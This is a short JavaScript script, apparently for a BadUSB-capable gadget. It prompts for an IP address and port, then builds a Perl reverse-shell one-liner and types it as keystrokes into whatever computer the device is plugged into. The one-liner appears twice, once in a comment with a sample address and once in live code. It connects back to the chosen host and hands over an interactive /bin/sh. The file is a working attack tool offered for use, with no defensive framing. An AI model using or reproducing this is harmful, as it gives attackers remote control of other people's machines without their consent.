var dialog = require("dialog");
var badusb = require("badusb");

var ip = dialog.prompt("",15,"IP:")
var port = dialog.prompt("",5,"Port:");
if (ip && port) {
    dialog.info("Connecting to " + ip + ":" + port);
    console.log("Connecting to " + ip + ":" + port);
}

//Perl reverse shell command
//perl -e 'use Socket;$ip="10.0.0.25";$port=8080;socket(S,PF_INET,SOCK_STREAM,getprotobyname("tcp"));if(connect(S,sockaddr_in($port,inet_aton($ip)))){open(STDIN,">&S");open(STDOUT,">&S");open(STDERR,">&S");exec("/bin/sh -i");};'
var cmd = "perl -e 'use Socket;$ip=\"" + ip + "\";$port=" + port + ";socket(S,PF_INET,SOCK_STREAM,getprotobyname(\"tcp\"));if(connect(S,sockaddr_in($port,inet_aton($ip)))){open(STDIN,\">&S\");open(STDOUT,\">&S\");open(STDERR,\">&S\");exec(\"/bin/sh -i\");};'";

if (badusb.setup()) {
    badusb.println(cmd);
    console.log("BadUSB mode enabled");
} else {
    dialog.info("BadUSB not available");
    console.log("BadUSB not available");
}